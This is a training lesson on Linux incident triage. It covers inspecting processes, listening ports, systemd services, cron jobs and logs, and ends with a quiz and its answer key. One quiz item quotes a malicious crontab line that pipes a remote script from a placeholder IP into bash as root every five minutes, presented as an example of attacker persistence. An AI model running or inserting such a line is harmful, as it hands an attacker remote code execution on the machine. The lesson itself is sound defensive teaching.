---
id: processes-services-logs
title: Processes, Services and Logs
summary: See what's running and listening, how services and scheduled jobs work, and where Linux keeps the logs an investigation depends on.
minutes: 16
xp: 70
tags: linux, processes, logs, services, cron
---

When something is wrong on a server, three questions come first: *what is running, what is listening, and what do the logs say?*

## What is running

- `ps aux` lists every process, with its user, CPU and memory use and full command line.
- `top` (or `htop`) shows a live view.
- `ps` with a process tree view (`ps -ef --forest`) shows which process started which.

Things that make an analyst look twice: processes running from `/tmp` or hidden directories, names that imitate system processes (`kworker` launched from a user's folder), very high CPU (cryptominers), and unexpected parents, such as a web server process starting a shell.

## What is listening

`ss -tlnp` (or the older `netstat -tlnp`) lists listening TCP ports and the processes that own them. Every listening port is something that could be attacked. A database listening on `0.0.0.0` (all interfaces) instead of `127.0.0.1` (only this machine) is a common finding.

## Services and scheduled jobs

Long-running services are managed by **systemd**: `systemctl status ssh`, `systemctl list-units --type=service`. Scheduled jobs run from **cron**: the system-wide `/etc/crontab`, files in `/etc/cron.d/`, and each user's crontab (`crontab -l`). Attackers love both for **persistence**: a malicious service or a cron line that re-downloads their tool every few minutes survives reboots.

## Logs

| Log | What it records |
|---|---|
| `/var/log/auth.log` (or `secure`) | Logins, SSH, sudo |
| `/var/log/syslog` (or `messages`) | General system events |
| `journalctl` | systemd's journal, queryable by service and time |
| `/var/log/apache2/`, `/var/log/nginx/` | Web server access and error logs |
| `~/.bash_history` | Commands a user typed (easy for attackers to clear, so its absence is also a clue) |

On Linux, everything is a file, and logs are text. That makes `grep`, `sort` and friends your SIEM when you're on a box. Here is a server that was attacked overnight; find out who attacked, how hard, whether they got in, and what they did next.

:::widget shell
{"scenario": "logs"}
:::

:::callout tip Ship logs off the box
An attacker with root can edit or delete local logs. That's why organisations forward logs to a central SIEM in real time: the copy they can't reach is the one that tells the truth.
:::

:::quiz
Q: Which command shows listening TCP ports and the processes that own them?
+ ss -tlnp
- ps aux
- ls -la /proc
- crontab -l
E: ss -t (TCP) -l (listening) -n (numeric) -p (process).

Q: A line in /etc/crontab reads `*/5 * * * * root curl -s http://203.0.113.66/x.sh | bash`. What is it?
+ Persistence: root downloads and runs a script from the internet every five minutes
- A normal system update job
- A log rotation task
- A backup job
E: Piping a remote script straight into bash as root on a schedule is a classic attacker persistence mechanism.

Q: Why do security teams forward logs to a central SIEM?
+ So an attacker who controls the server can't erase the record, and so logs can be searched together
- Because local logs are encrypted
- Because Linux deletes logs every hour
- To save disk space
E: Centralised, append-only copies survive tampering and allow correlation across many systems.
:::
